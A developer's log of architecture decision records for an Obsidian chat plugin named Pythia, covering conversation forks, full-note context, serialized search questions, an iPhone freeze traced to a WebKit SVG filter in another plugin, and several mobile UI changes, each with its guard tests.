- **Nothing fails silently.** `SummaryController.forkFromFavorites` catches and reports (`noticeFailure`), so its three callers may fire and forget; the pill's changes run through one `changeSeed` with the same catch; ↻ that finds nothing to take says why (`favoritesSeedAlreadyCurrent`, `favoritesSummaryMissing`, `forkSourceGone`); a vanished source or summary is no longer reported as "no favorites".
- **Forking demands a fingerprint.** `needsFreshSummaryToFork` regenerates a summary that has none (every one from before this ADR): without it a removed favorite is invisible, and the fork would carry an unstarred passage on every turn. The card keeps the softer `favoritesSummaryStale` — marking every older summary outdated would be noise.
- **Smaller:** `buildSummaryCard` takes `stale` from each caller instead of a timestamp plus an override; the pill opens the source through `viewShowing`, not a second copy of "open the source in the first leaf".
- **Answered, not changed: raw `addEventListener` on the new controls.** Hard rule 10 is about persistent elements (CLAUDE.md, *Event cleanup*); these buttons are rebuilt on every render and collected with their row, exactly like every other control in `ReferenceRowController` and `SummaryController`, which hold no `Component` to register on. Document and window listeners, which do leak, are confined by ESLint; none were added.
- **Guard narrowed:** `tests/anchorFootnotes.test.ts` looked for the literal `(Pythia`, which `getActiveViewOfType(PythiaSidebarView)` contains; it now matches `(Pythia` not followed by a letter — still every footnote format.

**Guards (addendum).** `tests/forkFromFavoritesView.test.ts` (× switches off and + back, prompt and `forkKind` checked, pill and banner repainted at once; ↻ repaints the count; ↻ with nothing to take says so; the first write holds the snapshot, theme and temperature; a summary without fingerprint is regenerated; a failure after the summary is a Notice; with two leaves the fork opens in the source's; the command takes the focused leaf; a passage fork's summary survives the source object being replaced and is saved); `tests/favoritesFork.test.ts` (`needsFreshSummaryToFork`; `off` validated; `forkKind` with `off`); `tests/ContextBuilder.test.ts` (not sent while off).

**Addendum 2 (same day): second review of PR #290.** Ten findings; all fixed.
- **A command's leaf is revealed.** `ViewManager.commandView` and `viewShowing` bring a loaded but hidden view forward (`revealLeaf`) before acting, as `activateView` always did — the first addendum had made *Summarize favorites* act in a collapsed sidebar or closed drawer.
- **After the regenerate, the world is checked again** (principle 7): if this leaf now shows another conversation, nothing is forked (`forkSourceLeft`) — opening the fork would replace what the user moved to; if the favorites changed meanwhile, `needsFreshSummaryToFork` is asked again and the fork stops (`favoritesChangedWhileSummarizing`) rather than seed a summary that no longer matches.
- **One fork at a time per view** (`SummaryController.forking`): a second tap during a slow regenerate says so instead of paying for a second summary and making a second fork.
- **A fork keeps the source's pinned answer language** (`outputLanguage` in `ForkFields`, for both kinds of fork); an inherited one stays undefined (principle 6). Research mode and answer citations are not copied: one is a default every new conversation takes, the other belongs to the template.
- **An empty summary for a passage fork says so** (`forkSummaryEmpty`); the fork still opens.
- **A passage fork of a fork from favorites inherits the snapshot** (user decision): every answer it branched from stood on it. It stays a *passage* fork — `forkKind` reads "favorites" only for a fork with no passage — so no ★; its pill names the original source through the snapshot's new `fromId` (`seedSourceId`), and ↻ asks that conversation.
- **The banner line is repainted by its owner**: `ForkController.repaintFavoritesLine`, reached through `ReferenceRowDeps.onForkedFavoritesChanged` — no longer a CSS-class lookup from the reference row.
- **The new controls' listeners have an owner** (revising the first addendum's answer): the favorites pill's and the card's fork button are registered on a `RenderSlot` child component per render, released on the next render and on dispose (`ReferenceRowController.dispose`, called from the view's `onClose`; `SummaryController.dispose`). The older controls in those files keep their raw listeners — a sweep of them is not this feature's.
- Doc comments moved back onto `ConversationService` and `ForkController`; `ConversationService`'s says forks live in `ForkService`.

**Guards (addendum 2).** `tests/forkFromFavoritesView.test.ts`: both lookups reveal the leaf; a leaf switched during the regenerate makes no fork and keeps the conversation moved to; a favorite removed during it makes no fork; a double tap makes one call and one fork; `outputLanguage` carried and inherited-stays-inherited; an empty passage-fork summary says so; a passage fork of a fork from favorites carries the snapshot, is a passage fork, sends it, and its pill names the original source.

**Addendum 3 (2026-10-06): two properties pinned by tests, no code change.**
- **One source, 1 … n forks.** Every press makes another fork, each with its own copy of the summary (switching one off leaves the others sending), all marked ★; only a press while one is still being made is refused (addendum 2). A fork that combines the favorites of several sources was offered and not chosen.
- **The carried summary is never summarized again.** It travels verbatim in `<forked_from_favorites>` on every turn. The fork's own conversation summary, its summary with title, and its favorites summary are built from its own messages and favorites only; a resume in summary mode reduces the messages, never the block; a passage fork of the fork copies the snapshot as it is. A current summary is taken without a model call.

**Guards (addendum 3).** `tests/BaseProvider.test.ts` (none of the three summary prompts contains the snapshot); `tests/ContextBuilder.test.ts` (the block verbatim under `resumeMode: "summary"` with an own summary); `tests/forkFromFavoritesView.test.ts` (three forks from one source: three copies, all ★, one switched off leaves the others, no summary call).



## ADR-256 — A reference note can be sent whole; a dropped citation is announced

**Context.** A career template attached 22 notes. Two of them, the briefing and the expertise & tools repository, arrived "shortened", and the answer's `### Expertise` and tools sections drew on what was left. The cause is not the size alone: `selectRelevantChunks` keeps the sections that match the *current message* (budget 12 000 chars), so for a message about a job posting the section the task needs was the one dropped. In the same run a web citation (`web:1`) matched no result of the answer. `resolveWebCitations` correctly drew no chip for it, but said so only in the debug log, so the answer showed a figure with no source and no explanation.

**Decision.**
- **`pythia_full: true` in a note's frontmatter** sends that note up to `FULL_NOTE_MAX_CHARS` (60 000 chars, ≈ 15 000 tokens) instead of the relevant sections up to 12 000. Explicit `true` only (`wantsFullNote`; a string, a number or a list is not a request). It is a ceiling, not an unlimited switch: a longer note is still an excerpt and still marked as one. A note a *search* picked never gets it (ADR-183: that budget is the plugin's choice). The flag lives in the note, not the template, so it needs no new field on `Conversation` or `PythiaTemplate`, no migration, and no entry in the stored-path lists; it applies wherever the note is attached.
- **A dropped web citation is a Notice** (`citationsDropped`, with the count), once per commit, beside the debug-log line. Pythia cannot tell that a number points at the *wrong* result (a kununu page cited as StepStone); that stays the model's error and the template's job (name the site beside the number).

**Not done.** A `full_notes:` list in the template (a second place that names a note, and a stored field to carry through a running conversation). A `read_note` tool for the model (a tool means the model chooses what to read at write time; ADR-178 refuses the same shape for the rewrite target). Linting the CV (a rule for one document type does not belong in the core).

**Guards.** `tests/fullNote.test.ts` (the flag sends the note whole; only an explicit `true`; an app without a metadata cache behaves as before; an auto-retrieved note is never widened; the ceiling holds and the note is marked an excerpt); `tests/toolCallWeb.test.ts` (a Notice naming the count when a citation matches no result, none when all do).

## ADR-257 — One question to Schreibstube at a time from the conversation panel

**Context.** Reported on an iPhone: search in the conversation panel, tap a result, and the conversation does not open; the caret keeps blinking in the field, and a few seconds later Obsidian reloads. With Schreibstube disabled the same search and tap work, so the reload comes from search by meaning (ADR-223). Pythia runs no model (ADR-224), but each question it asks makes Schreibstube run its model on the device. The panel asked after every 300 ms pause in typing, and nothing waited for the previous question, so typing with pauses sent several at once, and closing the panel stopped none of them. A conversation tapped meanwhile is drawn while that work still runs. On a phone, Schreibstube also read and decoded its whole conversation index once per question that arrived before the first read finished (fixed in Schreibstube in the same change).

**Decision.**
- **At most one question in flight**, held on `HistoryController` rather than per panel, because a question outlives the panel it was asked from. A question asked while one runs waits; a newer one replaces the waiting one, so after the running answer only the latest text is asked.
- **A question that was waiting is dropped** when the panel closes, the list is rebuilt or related mode takes the list (the existing `listGen` and `stopMeaning`).
- The debounce, the title rows and how answers are shown are unchanged. Desktop still finds by meaning as you type.

**Not done.** Asking by meaning on a phone only when the person presses something. It may still be needed if the reload persists, and it would change what the panel offers on a phone. Cancelling a question already sent: Schreibstube's API takes no signal (D-83).

**Guards.** `tests/historyPanel.test.ts`: one question at a time, and only the latest text afterwards; a reopened panel waits for a question the closed one left running; a closed panel asks nothing it was waiting to ask. All three fail against the code before this change.

### Addendum — review of PR #305: one gate, in the link

An xhigh review found the panel-level gate too narrow and too fragile:

- **It held per view, not per device.** Two leaves, a view rebuilt while a question ran, the palette modal (Browse / Resume conversations) and the other questions (`related`, `searchNotes` on every send) each asked Schreibstube on their own. **The gate is now `QuestionGate` in `services/questionGate.ts`, owned by `SchreibstubeLink`**, the one reader of Schreibstube, so every question from Pythia goes through it. Conversation searches share a lane: a newer one replaces one still waiting there. Other questions wait in order and are never replaced.
- **It had no owner that ended it** (principle 8). A question that never settled (Schreibstube reloaded mid-search, a hung model load) left the panel on titles only for the rest of the view's life, silently. **The gate gives a question up after `QUESTION_DEADLINE_MS` (30 s)**, logs it, answers `[]` and frees the slot. Its late answer is ignored.
- **Questions carry an `AbortSignal`.** An aborted question is answered `[]` at once and never runs if it was waiting. The panel aborts its question on close, on a new text and when related mode takes the list. The palette modal aborts its question and clears its pause timer on the next query and on close, so a tap that closes it within the pause asks nothing. `getRelatedConversations` passes on the signal it was already given.
- **A rebuild for the same text no longer runs the model twice.** The panel keeps its one question by text, asked or answered. A rebuild for the same text (a row deleted, related mode left) reuses it, and its answer is drawn into the rebuilt list.
- **Principle 7.** The answer re-reads the conversations from the store before drawing, so a conversation deleted, evicted or merged away while the question waited is not drawn.
- **Never silent, never unhandled.** The gate never rejects, including when reading Schreibstube's API throws. A throw while drawing the answer is logged with `describeErrorForLog`. The modal logs its failure too.
- **Simpler.** The controller-wide `meaningBusy` / `meaningNext` are gone. That also removes a closed panel's rebuild clearing a newer panel's waiting question.

Schreibstube changed alongside it (smsag/schreibstube#364): a source's searches run one after another, and the same question shares one answer. The stored conversation index is read once for every waiter; a stalled read is given up at 20 s, a failed one is tried once more, and an undecodable one is logged. A phone reads the index again when sync replaced it. Re-registration waits for a read in progress.

**Guards.** `tests/questionGate.test.ts` (one at a time; lane replacement; lanes do not cross; an aborted waiting question never runs; an aborted running one answers at once and holds the slot; the deadline frees the slot and logs; never rejects). `tests/schreibstubeLink.test.ts` (one question at a time across search, notes and related; only the latest of typed searches from any caller; a dropped question is never asked; an API that throws answers `[]`). `tests/historyPanel.test.ts` (close, a new text and related mode drop the question; a same-text rebuild reuses it and shows its answer; a conversation deleted meanwhile is not drawn). `tests/conversationSuggest.test.ts` (nothing asked after a close inside the pause; close and a newer query drop the question). Each of these fails against the code before the addendum.

## ADR-258 — A row that closes the panel takes the tap where it ends

> **The cause below is wrong; see the addendum at the end.** The freeze was a Vizardry canvas in sketch mode, which WebKit took 16–24 s to paint. `attachTap` stays on its own merits.

**Context.** The iPhone reload of ADR-257 was not the search. The reporter opened the panel *without searching*, tapped a conversation, and got the same freeze and reload. The caret appeared where they had tapped, and only with Schreibstube enabled. The same conversation opened from the command palette, through the same `setActiveConversation`, worked. With an empty conversation under the panel, every row opened fine. So the cause was the tap, not the opening: the row closed the panel inside its click handler, and WebKit, which hit-tests again for its own tap handling after the synthesized click, applied the rest of the gesture to the chat text the panel had just uncovered. ADR-257's gate stays: it is correct on its own, but it did not touch this path.

**Decision.**
- **`attachTap` (`ui/tapActivate.ts`)** is the one way a control that removes its own surface is activated. On touch it acts on `touchend` and calls `preventDefault`, which cancels the synthesized mouse events, the click and WebKit's tap handling, so nothing of the gesture outlives the surface. A pointer and the keyboard keep the click. A touch that moved more than 10 px is a scroll. A click within 800 ms of a handled tap is that tap's echo.
- **The conversation row uses it.** Its `allow` swallows the tap that ends a long-press (whose menu is open) and a tap that only stops the list's momentum (within 150 ms of a scroll).

**Not known.** Which element under the finger Schreibstube makes fatal is not established. The device log would say; the fix does not depend on it, because no tap reaches the chat any more.

**Guards.** `tests/tapActivate.test.ts` (a touch opens and is cancelled; the click echo does not open twice; a moved touch is a scroll and is not cancelled; a click opens; a refused tap is still cancelled; a cancelled touch does nothing). `tests/historyPanel.test.ts`: a touch on a row opens it and its `touchend` is cancelled, which fails against the click handler.

### Addendum — the cause was a Vizardry canvas, not the tap (2026-10-16)

**The cause recorded above is wrong.** Later tests on the device ruled it out. The freeze followed one conversation, a fork, wherever it was opened from: the panel, the command search, or with no search typed. It still happened with Schreibstube disabled and with search by meaning off. Every other conversation opened. The Mac opened the same fork without trouble. The earlier observations above (it only happened with Schreibstube enabled, every row failed, the palette worked) were not reproduced once the tests were split by conversation.

**What it was.** The fork's answers held three ` ```vizardry ` blocks. Obsidian's Markdown renderer hands those to the Vizardry plugin inside Pythia's panel. A note holding only the fork's `ost` block froze the iPhone the same way, with Pythia not involved. Since Vizardry 0.74.0 (its commit 563be02), its sketch mode applied its wobble filter (`feTurbulence` → `feDisplacementMap`) to every SVG shape with a fixed 200 000 × 200 000 user-space filter region. Chromium processes only the painted part. WebKit computes the whole region for every shape. Measured in Playwright WebKit at phone size: 16–24 s to paint one canvas, against 0.2 s in Chromium. On an iPhone, iOS ends the page before it finishes, which is the caret still blinking, then a reload. The fix is in Vizardry (branch `claude/sketch-filter-webkit-hang`, its ADR-029): the region is each shape's own box again (0.2–0.6 s in WebKit), and perfectly horizontal or vertical strokes, which such a box would hide, are left unfiltered.

**How it was found.** Pythia's own paths were ruled out first, each against the reporter's real `data.json`:
- every pattern the render path runs over a message, timed under JavaScriptCore: at most 39 ms per conversation;
- opening all 47 conversations through the view harness, desktop and mobile settings: at most 18 ms, the fork 4–5 ms;
- the fork's content, compared with every other conversation: the only content no other conversation had was three Vizardry framework types (`compass`, `ost`, `story`).

The test note then isolated the `ost` block, and sketch mode was on in the vault.

**`attachTap` stays.** It did not fix this, but what it does is right on its own terms. A control that removes its own surface should not let the rest of an iOS tap act on what it uncovered: WebKit does hit-test again after the synthesized click. It costs one helper and its tests, and the row's long-press and momentum rules would be needed with any handler. Its guards stay as they are. ADR-257's single question to Schreibstube stays for the same reason.

**Lesson, again.** ADR-257 and this ADR each took the reporter's path as the cause: first the search, then the tap. The question that split the problem was *which conversation*, and it was asked only after both releases. Before a fix ships for a freeze on one platform, establish whether it follows the content, the path, or the device. A Markdown block owned by another plugin is part of what Pythia draws, and part of the search.

---

## ADR-259 — The term note has a written contract

**Status:** Active

**Context:** ADR-149 made the term note the integration surface ("Pythia captures terms, other tools drill them"), and ADR-234 gave it a first outside reader, Schreibstube. Since 2026-10-21 Nimbus drills term notes as flashcards: the term on the front, the definition on the back, the first context below it. Nimbus re-implements `parseBody` in Swift. Nothing tied the two together, so a change here — renaming `## Discussion`, moving contexts into a property — would have left Nimbus showing wrong answers without anyone noticing.

**Decision:** `contracts/GLOSSARY.md` states what a reader may rely on: which notes are terms (`type: term`), where the term comes from (`term`, else the file name), and how the body splits into definition, contexts and discussion — `parseBody`'s rule, written down. `contracts/glossary-cases.json` holds the examples; `tests/glossaryContract.test.ts` runs them against `entryFromFrontmatter`, `parseBody` and `renderBody`, and Nimbus runs the same file against its reader. The cases include the rule's odd corners on purpose (a line after a quote is still definition; an indented `>` is no quote), because a second reader is where they would differ. The same files live in Nimbus (`Contracts/`), as Schreibstube and Nimbus already do for `RELATED.md`.

**Consequence:** a change to the term note's body, `type` or `term` is a change in both repositories, with the cases and their `version`. Properties outside the contract (`aliases`, `theme`, translations, provenance) stay free to change. +12 tests.

---

## ADR-260 — The selection toolbar reads the window the panel is in

**Status:** Active

**Context.** Since Obsidian 1.16 (*Native interface*, on by default on a phone) a phone's sidebar lives in a web view of its own, with its own document. It shares the JS context, so Pythia's `document` and `window` kept working and kept naming the main window. The toolbar listened for `selectionchange` there and read `window.getSelection()`, which is empty while the reader selects text in the panel. It never appeared: no Favorite, Branch, Merge, Pin, Define or Person on an iPhone. Obsidian relays some events between the windows, but not this one. A desktop popout has the same shape.

**Decision.** One path for every case, with no check for whether Native interface is on.
- **`ui/ownerWindow.ts`** answers which window an element is in: `selectionIn(el)`, `elementAt(node)` (by `nodeType`, because `instanceof Element` is false across windows before 1.16) and `listenOnOwnerDocument`.
- **The document is read when it is needed, never captured.** Obsidian moves the panel after it was built, and moves it back when the setting is switched off. The listener follows through `onWindowMigrated`, and is checked again on a touch in the chat. Each document gets one listener, owned by the view. An event from a window the panel has left is ignored.
- `readEntitySelection` takes the selection instead of reading one.
- The toolbar itself is unchanged: same place, same buttons, same order (user decision). iOS does not let a plugin add to its own selection menu.

**Not done.** Other surfaces still name the main window: outside-press dismissal, the inline picker, drag-to-pan, the action sheet's keys and the keyboard inset (D-84).

**Guards.** `tests/selectionWindow.test.ts`: the toolbar appears for a selection in the window the panel was moved to, also when only a touch announces it; the window it left is ignored; one listener per window; no file in `ui/` calls `window.getSelection()` or `document.getSelection()`. Also run in Chromium with the real controller moved into a second window and back: the old code stays hidden there, the new code shows the toolbar and Branch gets the passage. Not yet confirmed on an iPhone.

---

## ADR-261 — Send is the right end of the input

**Status:** Active

**Context.** Obsidian 1.16's native interface floats a round ✕ that closes the keyboard over the panel's bottom right corner. It sat on top of *Senden*. There is no API to hide or move it: the only official switch is *Native interface*, which turns all of it off. The code sends the ✕ to the iOS app as a button of the note toolbar, and removing it from that internal object would be a guess that could also take it away from notes.

**Decision** (the user's sketch).
- **One button on every device**: Send fills the right end of the input, from its top line to the bottom, flush with the panel's edge. A glyph, no caption; the label is its `aria-label`.
- **Four states**: accent with an arrow; pale while the field is empty (long press still opens the menu); the error colour with a square while an answer runs; a spinner while the optimizer runs.
- **A pocket around the ✕**, only where it is drawn: `has-native-chrome`, phone, not Android, keyboard open, not the left drawer. The arrow stays above it at any message length, and the colour continues behind the keyboard's rounded corner. Elsewhere the edge is straight and the arrow is centred.

**Trade-offs.** The ✕'s place is measured (44px, 8px from the right, 8px above the keyboard), because Obsidian does not report it. If it moves, the pocket is off, and Send still works. Text lines are about 42px shorter.

**How it is built.** `paintSend` in `ui/toolbarIcons.ts` is the one place that draws a state. `updateViewportInsets` sets `is-keyboard-open` with the padding it already computes. The look is `.pb-primary.is-edge` in the role block; the pocket is a pseudo-element with a fixed `clip-path`, so nothing is computed in script. Fills are opaque and never fade (ADR-155).

**Guards.** `tests/sendEdge.test.ts`, plus the role and cascade tests. Rendered in Chromium with Obsidian 1.16's own app.css for phone, phone without the native interface, and desktop. Not yet confirmed on an iPhone.

---

## ADR-262 — Conversation settings open inside the panel

**Status:** Active

**Context.** On a phone Obsidian 1.16 opens a dialog in its main window and closes the sidebar for it. Its own sidebar button then stays on top, exactly on the dialog's ✕ (reported with a screenshot). Obsidian's code is meant to hide that button for a dialog; why it does not is open. Three ways out were drawn: wait for a fix, move our ✕ to the left, or draw the settings inside the panel with a back button at the left.

**Decision** (user's choice: the back button). `ui/ConversationSettingsPanel.ts` draws the settings over the chat, like the conversation panel does.
- **One path on every device.** The dialog is gone, also on a desktop.
- **Top row: ‹ · title · Save**, always in view. ‹ and Escape leave without saving, as ✕ and *Cancel* did, so *Cancel* went. Save moved up from the end of a long form, which also keeps it out of the corner where Obsidian floats its keyboard ✕ (ADR-261).
- **The sidebar stays open**, and the reader is back at the same place in the chat.

**Details that matter.**
- The panel can stay open while things change around it. Save reads the conversation again instead of writing to the object it was opened with, and a switch to another conversation closes it (principle 7).
- Both buttons act on `attachTap` (ADR-258): they remove the surface they sit on.
- A surface at `inset: 0` covers the padding Obsidian gives the view for its floating bar, so its scroll area repeats that reserve. The conversation list had the same fault, its last rows ending under the bar, and is fixed by the same rule.
- `padListAboveKeyboard` moved out of `HistoryController` and serves both.

**Trade-offs.** Settings take the panel's width, so on a desktop they are narrower than the dialog was. Unsaved changes are dropped without a question, as before.

**Not done.** The other dialogs (D-85).

**Guards.** `tests/conversationSettingsPanel.test.ts`; the role and cascade tests mount the controls inside the panel. Rendered in Chromium with Obsidian 1.16's app.css for phone (light, dark, scrolled) and desktop. Not yet confirmed on an iPhone.

### Addendum (2026-12-23): it slides down to close, and ‹ is gone

User's idea. The panel covers the chat, so it leaves the way it came: a **chevron pointing down**, centred at the top edge, closes it on a tap, and the whole top slides down under the finger. ‹ is removed. Save stays beside the title.

- **A slide does not discard.** It is the one way out that happens by accident, so with unsaved changes the panel springs back and a Notice names both ways on: Save, or the chevron. The chevron and Escape still discard, as before.
- **Only the top drags.** The rows below scroll, and a slider sits among them. A mouse does not drag; it has the chevron.
- **One drag-to-dismiss**: `ui/swipeDown.ts`, taken out of `ActionSheet` and shared. It closes past 80px or on a flick (the sheet's comment promised a flick, its code had none). A gesture the system cancels springs back; the sheet used to close on it.
- `data-ignore-swipe` on the top keeps Obsidian from reading the slide as its own gesture.
- With reduced motion there is no animation and the panel closes at once.
- The strings moved to `locales/conversationSettings.{en,de}.ts`; `de.ts` was at its size limit.

Driven with real touch events in Chromium: short drag, long drag, start on the chevron, unsaved changes, tap, reduced motion. Not yet confirmed on an iPhone.

### Addendum 2 (2026-12-23): the action sheet had the same fault

Reported with a screenshot: Send's long-press menu docks at the very foot of the sidebar, so Obsidian's bar covered its last row. The same sheet serves the header's ⌄ menu and the effort and language pickers. It now takes the reserve the two panels take, and `padListAboveKeyboard` lifts it when it is opened while typing. `tests/nativeBar.test.ts` lists every surface at `inset: 0` with the element at its foot, and fails on a new one that has no reserve.

---

### ADR-263 — The input can no longer be minimized
**Date:** 2026-12-23
**Status:** accepted. Withdraws ADR-037 and ADR-039.

**Context:** The arrow in the input toolbar hid the composer, the reference row and Send, leaving the icons. Obsidian 1.16 brings its own ✕ beside the keyboard on the phone, and the arrow took a sixth place in a toolbar that shares its row with the warning and the model suggestion.

**Decision:** The arrow is removed on every device, with everything that existed for it: the `collapsed` class and its rules, the four "expand first" calls in the attach, save, template and optimize actions, `ReferenceRowDeps.isInputCollapsed`, and the two strings. The state was never stored, so there is nothing to migrate.

**Consequences:** The two controls do not do the same thing. Obsidian's ✕ puts the keyboard away; it does not hide the input. On a desktop, and on a phone while reading, the input now always takes its two lines. Accepted by the user, who asked for the removal.
